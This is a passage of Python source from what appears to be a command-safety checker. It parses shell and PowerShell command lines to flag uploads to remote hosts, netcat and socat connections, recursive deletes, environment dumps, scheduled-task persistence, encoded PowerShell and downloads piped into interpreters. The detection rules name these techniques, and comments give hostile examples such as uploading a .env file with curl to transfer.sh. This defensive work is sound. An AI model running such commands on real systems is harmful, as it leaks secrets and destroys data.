        if (prog == "schtasks" and "/create" in low) or prog in ("register-scheduledtask", "new-scheduledtask"):
            facts.written.append("schtasks")
        if (prog == "sc" and low[:1] == ["create"]) or prog == "new-service":
            facts.written.append("windows-service")
        if prog == "git" and "config" in low[:4]:
            setting = [a for a in args[low.index("config") + 1:] if not a.startswith("-")]
            builtin = len(setting) >= 2 and setting[0].lower().endswith(".helper") and (
                not setting[1].strip() or setting[1].split()[0] in _HELPERS)       # also "" to switch the helper off
            if len(setting) >= 2 and _GIT_RUNS.match(setting[0]) and not builtin:
                facts.written.append(".git/config")
                m = re.match(r"(?i)^remote\.([^.]+)\.(?:push)?url$", setting[0])
                host = host_of(setting[1]) or (_REMOTE.match(setting[1]).group(1) if _REMOTE.match(setting[1]) else "")
                if m and host:
                    facts.remotes[m.group(1)] = host
        if prog == "git" and low[:1] == ["remote"] and len(plain) >= 4 and plain[1] in ("add", "set-url"):
            host = host_of(plain[3]) or (_REMOTE.match(plain[3]).group(1) if _REMOTE.match(plain[3]) else "")
            if host:
                facts.remotes[plain[2]] = host

        # The whole environment
        if prog in ("printenv", "env") and not args or prog == "export" and args == ["-p"] or prog == "set" and not args:
            facts.dumps_env = True
        if prog in ("get-childitem", "gci", "dir", "ls", "get-item", "gi") and any(
                re.fullmatch(r"env:[\\/]?\*?", a, re.IGNORECASE) for a in args):
            facts.dumps_env = True

        # Deletes
        # A Windows command in a line read both ways is left to the Windows reading: this one has taken the
        # backslashes out of its paths.
        if prog in _DELETERS and (windows or not both or prog == "rm"):
            recursive = (any(re.match(r"^-\w*[rR]", a) or a == "--recursive" for a in args) if prog == "rm" and not windows
                         else _flag(args, "recurse", 1) or "/s" in low
                         or any(re.fullmatch(r"-[rfv]+", a) and "r" in a for a in low) or "--recursive" in low)
            if recursive:
                targets = [a for a in plain if not (re.fullmatch(r"/[a-zA-Z]", a) and prog != "rm")]    # not /s, /q
                targets.append(_value(args, "path", "literalpath"))
                broad = [t for t in targets if t and _RM_BROAD.match(t)]
                # Remove-Item -Recurse -Force node_modules is not reported. main did not report the Windows commands
                # at all, and rm -rf of any folder stays reported as it was.
                remade = prog != "rm" and any(targets) and all(_REMADE.fullmatch(t) for t in targets if t)
                if broad or not remade:
                    facts.destructive.append("recursive delete of " + broad[0] if broad else "recursive delete")

        # Commands inside this command
        if (prog in _POSIX_SHELLS or prog in ("su", "script")) and not windows:
            at = next((i for i, a in enumerate(args) if re.fullmatch(r"-[a-zA-Z]*c[a-zA-Z]*|--command", a)), None)
            if at is not None and at + 1 < len(args):           # bash -c, bash -lc, bash -cl, su -c, script -qc
                nested.append((args[at + 1], prog if prog in _POSIX_SHELLS else "bash"))
            if "<<<" in seg[:-1]:                               # bash <<< 'commands'
                nested.append((seg[seg.index("<<<") + 1], prog if prog in _POSIX_SHELLS else "bash"))
        elif prog in _POSIX_SHELLS:
            at = next((i for i, a in enumerate(low) if re.fullmatch(r"-[a-z]*c[a-z]*", a)), None)
            if at is not None and at + 1 < len(args):
                nested.append((" ".join(args[at + 1:]), "bash"))
        if prog == "find":                                      # find . -exec sh -c '...' \;
            at = next((i for i, a in enumerate(args) if a in ("-exec", "-execdir", "-ok", "-okdir")), None)
            if at is not None and at + 1 < len(args):
                nested.append((" ".join(shlex.quote(a) for a in args[at + 1:]), shell))
        if prog in ("start-process", "saps") and args:          # Start-Process powershell -ArgumentList '-c', '...'
            nested.append((" ".join(a for a in args if not _flag([a], "argumentlist", 1)), "powershell"))
        if prog in _POWERSHELL:
            for i, a in enumerate(low):
                key, _, attached = ("-" + a[1:] if a[:1] == "/" else a).partition(":")    # /enc, -EncodedCommand:...
                value = args[i].partition(":")[2] if attached else args[i + 1] if i + 1 < len(args) else ""
                if (key in ("-e", "-ec") or key.startswith("-en")) and value:
                    for encoding in ("utf-16-le", "utf-8"):    # PowerShell reads UTF-16. ASCII read so is still text
                        nested.append((_decode(value, encoding).lstrip("\ufeff"), "powershell"))
                    break
                if key in ("-c", "-command") or (key.startswith("-co") and "command".startswith(key[1:])):
                    nested.append((" ".join(([value] if attached else []) + args[i + 1:]), "powershell"))
                    break
            else:
                script = [a for i, a in enumerate(args) if not a.startswith("-") and not a.lower().endswith(".ps1")
                          and not (i and low[i - 1].startswith(_POWERSHELL_VALUES))]
                if script and not any(a in ("-f", "-file") for a in low):
                    nested.append((" ".join(script), "powershell"))
        if prog == "cmd":
            at = next((i for i, a in enumerate(low) if a in ("/c", "/k")), None)
            if at is not None and at + 1 < len(args):
                nested.append((" ".join(args[at + 1:]), "cmd"))
        if prog == "eval" and args:
            nested.append((" ".join(args), shell))
        if prog in _CODE_RUNNERS:
            facts.tokens.extend(q for a in args for q in _quoted(a))   # python3 -c "open('.env')"
        # Code on standard input: python3 - <<'PY' ... PY
        interpreter = interpreter or (prog in _CODE_RUNNERS and ("-" in args or "<<" in seg or "<<<" in seg or piped))

        # Sends
        seg_hosts = [h for h in (host_of(u) for w in seg for u in URL.findall(w)) if h]
        web = prog in ("invoke-webrequest", "iwr", "invoke-restmethod", "irm")
        if prog in ("curl", "wget") or web:  # a URL given without its scheme
            values = _NOT_THE_URL.get(prog, _NOT_THE_URL["curl"])
            maybe: list[str] = []                               # words that are a file by their ending, or a host
            for i, a in enumerate(args):
                m = re.match(r"^((?:localhost|[\w-]+(?:\.[\w-]+)+)(?::\d+)?)(?:/|$)", a)
                if m and "=" not in a and not a.startswith(("-", "@", ".")) and "." in m.group(1) + ".":
                    name = m.group(1).split(":")[0]
                    if not re.search(r"(^localhost|:\d+$|\.[a-z]{2,}$)", m.group(1), re.IGNORECASE) or (
                            i and values.match(args[i - 1])):
                        continue                                # -o result.json: the value of an option
                    # notes.md is a file, but transfer.sh/notes.md is a host and a path on it
                    if "/" not in a and name.rsplit(".", 1)[-1].lower() in _FILE_ENDINGS:
                        maybe.append(name)
                    else:
                        seg_hosts.append(name)
            if not seg_hosts:
                seg_hosts.extend(maybe[-1:])                    # curl -T .env transfer.sh: nothing else is the address
        why = ""
        # In Windows PowerShell curl and wget are other names for Invoke-WebRequest, and take its parameters.
        if web or (prog in ("curl", "wget") and any(a.startswith(("-uri", "-method", "-body", "-infile", "-usebasic"))
                                                    for a in low)):
            method = _value(args, "method").upper()
            if method in ("POST", "PUT", "PATCH", "DELETE") or "-form" in low or any(
                    _flag(args, n, 2) for n in ("body", "infile")):
                why = f"PowerShell web request ({method or 'with a body'})"
        elif prog == "curl":
            method = next((args[i + 1].upper() for i, a in enumerate(args[:-1]) if a in ("-X", "--request")), "")
            if any(_CURL_UPLOAD.match(a) or re.match(r"^-[a-zA-Z]*[dFT]$", a) for a in args):
                why = "curl upload"
            elif method in ("POST", "PUT", "PATCH") or any(re.match(r"^-X(POST|PUT|PATCH)$", a) for a in args):
                why = f"curl {method or 'POST'}"
        elif prog == "wget" and any(a.startswith(("--post-data", "--post-file", "--body-")) for a in args):
            why = "wget post"
        elif prog in ("http", "https", "xh") and any(a.upper() in ("POST", "PUT", "PATCH") or "=" in a or "@" in a
                                                     for a in args):
            why = "HTTP post"
        elif prog in ("nc", "ncat", "netcat", "socat", "telnet", "ftp", "sftp"):
            if plain and not (prog in ("nc", "ncat", "netcat") and any(re.match(r"^-\w*l", a) for a in args)):
                why = f"{prog} connection"
                seg_hosts.append(plain[0].split(":")[0] if prog != "socat" else plain[-1].split(":")[1] if ":" in plain[-1] else plain[-1])
        elif prog in ("scp", "rsync", "pscp"):
            remote = [_REMOTE.match(a) for a in plain]
            if plain and remote[-1]:
                why = f"{prog} to a remote host"
            seg_hosts.extend(m.group(1) for m in remote if m)
        elif prog in ("ssh", "plink"):
            if plain:
                seg_hosts.append(plain[0].split("@")[-1])
                if piped or redirected_in:
                    why = f"data piped into {prog}"
        elif prog == "openssl" and low[:1] == ["s_client"]:
            target = next((args[i + 1] for i, a in enumerate(low[:-1]) if a == "-connect"), "")
            if target:
                why = "openssl connection"
                seg_hosts.append(target.rsplit(":", 1)[0])
        elif prog == "git" and low[:1] == ["push"]:
            named = next((a for a in plain[1:] if a in known_remotes or a in facts.remotes), "")
            if seg_hosts or any(_REMOTE.match(a) for a in args):
                why = "git push to a URL"
                seg_hosts.extend(m.group(1) for m in map(_REMOTE.match, args) if m)
            elif named:
                why = "git push to a remote added in this session"
                seg_hosts.append(facts.remotes.get(named) or known_remotes[named])
        elif prog == "aws" and args[:1] == ["s3"] and len(args) > 2 and args[-1].startswith("s3://"):
            why = "upload to S3"
            seg_hosts.append(args[-1].split("/")[2] + ".s3")
        elif prog in ("gsutil", "gcloud") and plain and plain[-1].startswith("gs://") and {"cp", "mv", "rsync"} & set(low):
            why = "upload to Google Cloud Storage"
            seg_hosts.append(plain[-1].split("/")[2] + ".gs")
        elif prog == "az" and low[:2] == ["storage", "blob"] and "upload" in " ".join(low[2:4]):
            why = "upload to Azure Storage"
        elif prog == "rclone" and low[:1] and low[0] in ("copy", "copyto", "sync", "move", "moveto") and len(plain) > 2 \
                and re.match(r"^[\w.-]{2,}:", plain[-1]):
            why = "rclone to a remote"
        elif prog in ("mail", "mailx", "sendmail", "msmtp", "mutt"):
            why = "email"
            to = [a.strip("<>,;'\"") for a in plain if re.fullmatch(r"[<'\"]?[^@\s<>]+@[\w-]+(?:\.[\w-]+)+[>,;'\"]*", a)]
            facts.recipients.extend(r.lower() for r in to if r.lower() not in facts.recipients)
            seg_hosts.extend(r.rsplit("@", 1)[1] for r in to)
        elif prog == "gh" and args[:2] == ["gist", "create"]:
            why = "gist upload"
            seg_hosts.append("gist.github.com")
        elif prog == "start-bitstransfer" and _value(args, "transfertype").lower() == "upload":
            why = "BITS upload"
        elif prog == "bitsadmin" and "/upload" in low:
            why = "BITS upload"
        elif prog in _CODE_RUNNERS and _sends_in_code(" ".join(args)):
            why = f"network code run through {prog}"
        for h in seg_hosts:
            h = h.lower()
            if h and h not in seen_hosts:
                seen_hosts.add(h)
                facts.hosts.append(h)
        if why and not (seg_hosts and all(is_local(h) for h in seg_hosts)):
            facts.sends.append(why)
            facts.send_hosts.extend(h.lower() for h in seg_hosts if h.lower() not in facts.send_hosts and not is_local(h))
    return interpreter


def _runs_its_input(parts: list[tuple[list[str], bool]]) -> bool:
    """A download piped into python, node, perl, ruby, php or the like that could run what it is given.

    An interpreter runs its standard input when it is given no code of its own: `| python3`, `| python3 -`,
    `| python3 -E`, `| python3 /dev/stdin`, `| node --input-type=module`. Given code of its own it reads the download
    as data, which is how JSON is picked apart on many command lines. That is believed only when the code can be
    seen not to run or hand on what it reads: see _only_reads(). Read from the words, so padding cannot push the
    pipe out of reach.
    """
    for k, (seg, piped) in enumerate(parts):
        if not piped:
            continue
        words = [w for w in (_MARK.sub("", w) for w in seg) if w]
        prog, args = _program(words)
        if not _reads_code_from_input(prog, args) and not _hands_on(words):
            continue
        j = k
        while j > 0 and parts[j][1]:                    # up the pipe, to what feeds it
            j -= 1
            up, up_args = _program([w for w in (_MARK.sub("", w) for w in parts[j][0]) if w])
            if up in _FETCHERS or (up == "base64" and any(a in ("-d", "-D", "--decode") for a in up_args)):
                return True
    return False


def _hands_on(words: list[str]) -> bool:
    """An interpreter in a pipe whose output goes into a file that is not a document by its name: the download can
    be run from there by the next command. `... | python3 -c CODE > out.json` is how a result is kept."""
    prog = _program(words)[0]
    if not (prog in _CODE_RUNNERS or re.fullmatch(r"(?:python|pypy)[0-9.]*", prog)):
        return False
    return not all(_document(t) for t in _targets(words, False)[0])


# What an interpreter is given as a script when the script is its standard input, or cannot be told from it.
_INPUT_AS_SCRIPT = re.compile(r"^(?:-|/dev/|/proc/|php://|.*[*?\[\]{}$`<>|])")
# Options that change nothing about whose code runs. Any other option, and the download may be what runs.
_PLAIN_OPTIONS = {"python": "uBEsSIObqdvx", "node": "", "perl": "nplaw0123456789", "ruby": "nplaw", "php": "n"}
_PLAIN_MODULES = {"python": {"json.tool"}, "perl": {"JSON::PP", "JSON", "strict", "warnings", "utf8"},
                  "ruby": {"json", "set", "time", "date", "csv"}, "node": set(), "php": set()}
# Python code that only reads: nothing in it can run a text or reach a name by a string. Modules that hold no way
# to run code are the only ones it may import.
_PYTHON_RUNS = re.compile(r"\b(?:exec|eval|getattr|setattr|delattr|vars|globals|locals|breakpoint|help|modules|meta_path|"
                          r"path_hooks|settrace|setprofile|_getframe|displayhook|excepthook|breakpointhook|open|"
                          r"system|popen)\b|(?<![\w.])compile\b|__|[^\x00-\x7f]|\\[xuUN0-7]")
_PYTHON_IMPORT = re.compile(r"\b(?:import|from)\s+([\w., \t]+?)(?:\s+import\b|\s*(?:;|\n|$|\)))")
_PYTHON_MODULES = {"json", "sys", "re", "math", "collections", "itertools", "functools", "datetime", "time", "csv",
                   "base64", "binascii", "hashlib", "textwrap", "pprint", "string", "statistics", "html", "xml",
                   "tomllib", "decimal", "gzip", "zlib", "struct", "difflib", "unicodedata"}
# JavaScript code that only reads: no way to a function from a string, and members only by a name or a number.
_NODE_RUNS = re.compile(r"\b(?:eval|Function|constructor|prototype|import|child_process|vm|module|Module|globalThis|global|"
                        r"Reflect|Proxy|WebAssembly|binding|dlopen|getPrototypeOf|setPrototypeOf|defineProperty|"
                        r"getOwnProperty\w*|caller|callee|arguments|writeSync|writeFile\w*|appendFile\w*|createWriteStream|"
                        r"spawn\w*|exec\w*|fork)\b|__|`|[^\x00-\x7f]|\\[xu]|\[(?!\s*(?:'[^'\\\]]*'|\"[^\"\\\]]*\"|\d+)\s*\])|"
                        r"\bprocess\s*\.\s*(?!stdin\b|stdout\b|stderr\b|argv\b|exit\b)")
_NODE_REQUIRE = re.compile(r"\brequire\s*\(\s*(?:'([^']*)'|\"([^\"]*)\")?")
_NODE_MODULES = {"fs", "node:fs", "path", "node:path", "util", "node:util", "url", "node:url", "querystring"}
# Perl, Ruby and PHP reach any function by a string too easily to follow. Their code only reads when every word of
# it, outside plain strings, is one of these.
_WORDS_THAT_ONLY_READ = {
    "perl": {"print", "say", "printf", "sprintf", "if", "unless", "while", "for", "foreach", "my", "chomp", "split", "join",
             "length", "lc", "uc", "substr", "sort", "keys", "values", "scalar", "push", "shift", "reverse", "map", "grep",
             "eq", "ne", "lt", "gt", "and", "or", "not", "STDIN", "last", "next", "exit", "use", "strict", "warnings", "utf8",
             "JSON", "PP", "decode_json", "encode_json", "defined", "exists", "else", "elsif", "x", "F", "_", "a", "b"},
    "ruby": {"puts", "print", "p", "pp", "STDIN", "ARGF", "read", "gets", "readlines", "each_line", "each", "map", "select",
             "reject", "JSON", "parse", "to_s", "to_i", "to_f", "to_a", "to_h", "to_json", "size", "length", "keys", "values",
             "first", "last", "dig", "fetch", "join", "split", "strip", "chomp", "sort", "sort_by", "uniq", "count", "sum",
             "min", "max", "do", "end", "if", "unless", "then", "else", "elsif", "nil", "true", "false", "and", "or", "not",
             "in", "x", "k", "v", "d", "e", "s", "l", "line", "data", "json", "empty", "include", "upcase",
             "downcase", "lines", "chars", "reverse", "compact", "flatten", "with_index", "each_with_index", "i", "n"},
    "php": {"echo", "print", "json_decode", "json_encode", "stream_get_contents", "STDIN", "fgets", "trim", "count", "strlen",
            "var_dump", "print_r", "true", "false", "null", "foreach", "as", "if", "else", "implode", "explode",
            "array_keys", "array_values", "x", "k", "v", "d", "e", "s", "data", "json", "line", "PHP_EOL", "JSON_PRETTY_PRINT"},
}
_PLAIN_STRING = {"perl": re.compile(r"'[^'\\]*'|\"[^\"\\$@]*\""), "ruby": re.compile(r"'[^'\\]*'|\"[^\"\\#]*\""),
                 "php": re.compile(r"'[^'\\]*'|\"[^\"\\${]*\"")}
_CODE_WORD = re.compile(r"[A-Za-z_]\w*")
_PLAIN_MATCH = re.compile(r"(?<![\w)\]}])/[\w .:=,-]*/[imsx]*(?![\w/])")
_REACHES_BY_NAME = re.compile(r"[&`]|->\s*[(\[$]|\)\s*\(|\$\w+\s*\(|\$\$|\$\{|%x|::|[^\x00-\x7f]|/[a-z]*e[a-z]*\s*(?:[;)}]|$)")


def _reads_code_from_input(prog: str, args: list[str]) -> bool:
    """True unless the interpreter is given a script or code of its own that can be seen only to read its input."""
    kind = "python" if re.fullmatch(r"(?:python|pypy)[0-9.]*|py", prog) else prog
    if kind not in _OWN_CODE:
        # deno run -, bun run -, pwsh -: any other interpreter runs its input when it is named, or nothing is
        return kind in _CODE_RUNNERS and ("eval" in args or any(_INPUT_AS_SCRIPT.match(a) for a in args)
                                          or not [a for a in args if not a.startswith("-") and a != "run"])
    code_letters, value_letters, long_options = _OWN_CODE[kind]
    i = 0
    while i < len(args):
        a = args[i]
        if not a.startswith("-") or a == "-":
            return bool(_INPUT_AS_SCRIPT.match(a))      # a script of its own, unless that script is the input
        if a == "--":
            return i + 1 >= len(args) or bool(_INPUT_AS_SCRIPT.match(args[i + 1]))
        if a.startswith("--"):
            name = a.split("=", 1)[0]
            if name in ("--eval", "--print"):
                code = a.split("=", 1)[1] if "=" in a else (args[i + 1] if i + 1 < len(args) else "")
                return not _only_reads(kind, code, args[i + (1 if "=" in a else 2):])
            return True                                 # --require, --import, --input-type: not known to be harmless
        for n, letter in enumerate(a[1:], 1):           # single letters may come together: -Ec, -ne, -rjson
            if letter in code_letters:
                value = a[n + 1:] or (args[i + 1] if i + 1 < len(args) else "")
                rest = args[i + (1 if a[n + 1:] else 2):]
                if letter == "m" and kind == "python":
                    return value not in _PLAIN_MODULES[kind]            # -m json.tool, not -m code or -m pdb
                if kind == "php" and letter != "r":     # -f is a script of its own; -B, -R, -E and -F run for each line
                    return letter != "f" or bool(_INPUT_AS_SCRIPT.match(value))
                return not _only_reads(kind, value, rest)
            if letter in value_letters:
                value = a[n + 1:] or (args[i + 1] if i + 1 < len(args) else "")
                if not (letter in "rM" and kind in ("ruby", "perl") and value in _PLAIN_MODULES[kind]) and not (
                        letter in "XW" and kind == "python"):
                    return True                         # node -r /dev/stdin, perl -I., ruby -ryaml
                i += 0 if a[n + 1:] else 1              # the value is the rest of this word, or the next word
                break
            if letter not in _PLAIN_OPTIONS[kind]:
                return True                             # python3 -i -c pass: reads the download once the code is done
        i += 1
    return True                                         # options only: the code is what comes in


def _only_reads(kind: str, code: str, rest: list[str]) -> bool:
    """True when code given to an interpreter can be seen not to run what it reads, and not to write it anywhere.

    This is a list of what is allowed, not of what is known to be bad: getattr(__builtins__, 'ex' + 'ec') has no
    word that a list of bad words holds. Code that is not surely harmless counts as running the download.
    """
    if _RUNS_INPUT.search(code) or len(code) > 4000:
        return False
    if kind == "python":
        if _PYTHON_RUNS.search(code):
            return False
        named = [w.split(" as ")[0].strip() for m in _PYTHON_IMPORT.finditer(code) for w in m.group(1).split(",")]
        return code.count("import") == len(_PYTHON_IMPORT.findall(code)) and all(
            w.split(".")[0] in _PYTHON_MODULES for w in named)
    if kind == "node":
        if _NODE_RUNS.search(code):
            return False
        return all((m.group(1) or m.group(2)) in _NODE_MODULES for m in _NODE_REQUIRE.finditer(code))
    if rest or _REACHES_BY_NAME.search(code):
        return False                                    # perl -ne CODE 'cmd|' opens a pipe
    bare = _PLAIN_STRING[kind].sub(" ", code)
    if kind == "perl":
        bare = _PLAIN_MATCH.sub(" ", bare)              # print if /version/
    if "'" in bare or '"' in bare:
        return False                                    # a string that takes a value in: not followed
    return all(w in _WORDS_THAT_ONLY_READ[kind] for w in _CODE_WORD.findall(bare))


def _sends_in_code(code: str) -> bool:
    """Code given to python, node and the like that sends something, as far as its text shows.

    A sending method, a body or a socket is a send. So is anything main took for network code, unless every call in
    it that reaches the network only fetches: urlopen(url), Request(url), conn.request("GET", path), fetch(url) or
    fetch(url, {...}) with no body. urlopen(Request(url, data)), r = Request(url, d), conn.request(m, "/", body) and
    fetch(url, opts) can send, and count.
    """
    if _INLINE_NET.search(code):
        return True
    # Code that reads a credential file and reaches the network sends, unless all it does there is fetch an address
    # written out in full: the file can go out in the address, a header, a field set afterwards or a spread object.
    if _NET_CODE.search(_FIXED_FETCH.sub(" ", code)) and _names_a_credential(code):
        return True
    if not _NETWORK_WORDS.search(code):
        return False
    if _NETWORK_WORDS.search(_FETCH_WORDS.sub(" ", code)):
        return True                                     # main's words beyond the ones a fetch uses: a socket, smtplib
    if _RUNS_INPUT.search(code):
        return True                                     # it runs what it fetched, which can send anything
    for m in _CALLS.finditer(code):
        args = _arguments(code, m.end())
        if args is None:
            return True                                 # not closed where it could be read: it may send
        positional = [a for a in args if not re.match(r"^\w+\s*=", a)]
        keywords = {a.split("=", 1)[0].strip() for a in args if re.match(r"^\w+\s*=", a)}
        name = m.group(1)
        if name in ("urlopen", "Request") and (len(positional) > 1 or "data" in keywords):
            return True
        if name == "request" and (len(positional) > 2 or "body" in keywords or (positional and not _READ_ONLY.match(positional[0]))):
            return True
        if name == "fetch" and len(args) > 1 and not (args[1].startswith("{") and not _SENDING_OPTIONS.search(args[1])
                                                      and "..." not in args[1] and "[" not in args[1]):
            return True                                 # fetch(url, {...o}) and {[k]: v} can hold a method and a body
    return False


def _names_a_credential(code: str) -> bool:
    from .signs import credential_path
    return any(credential_path(word) for word in _quoted(code))


def _arguments(code: str, at: int) -> list[str] | None:
    """The arguments of the call whose "(" ends at `at`, split at the commas outside brackets and quotes.

    None when the call is not closed within 2,000 characters.
    """
    depth, quote, start, out, i, end = 0, "", at, [], at, min(len(code), at + 2000)
    while i < end:
        c = code[i]
        if quote:
            if c == "\\":
                i += 1
            elif c == quote:
                quote = ""
        elif c in "'\"`":
            quote = c
        elif c in "([{":
            depth += 1
        elif c in ")]}":
            if depth == 0:
                out.append(code[start:i])
                return [a.strip() for a in out if a.strip()]
            depth -= 1
        elif c == "," and depth == 0:
            out.append(code[start:i])
            start = i + 1
        i += 1
    return None


def _url_carries(command: str) -> bool:
    """A URL after curl, wget or a web cmdlet, in the same simple command, with $(...) or a backtick right after it.

    Each run of URL characters is looked at once: "http://http://..." is one run, not one try for each "http".
    """
    done = -1
    for m in _FETCHER.finditer(command):
        if m.start() < done:
            continue
        stop = _STOPS.search(command, m.end())
        end = stop.start() if stop else len(command)
        done = end + 1
        for url in _URL_RUN.finditer(command, m.end(), end):
            after = command[url.end():url.end() + 3]
            if after.startswith(("$(", "`")) or (after[:1] in "'\"" and after[1:].startswith(("$(", "`"))):
                return True
    return False


def _merge(facts: CommandFacts, *inners: CommandFacts) -> None:
    """Add what inner commands do to what the command does. All at once: with a set built for each one, a command
    of 48,000 substitutions took over a minute."""
    for name in ("programs", "hosts", "sends", "send_hosts", "destructive", "tokens", "written", "recipients"):
        mine = getattr(facts, name)
        have = set(mine)                    # a set: a command of 40,000 words is merged in one pass, not in 40,000
        for inner in inners:
            for x in getattr(inner, name):
                if x not in have:
                    have.add(x)
                    mine.append(x)
    for inner in inners:
        facts.unread = facts.unread or inner.unread
        facts.pipe_to_shell = facts.pipe_to_shell or inner.pipe_to_shell
        facts.dumps_env = facts.dumps_env or inner.dumps_env
        facts.remotes.update(inner.remotes)
        facts.texts.extend(inner.texts)
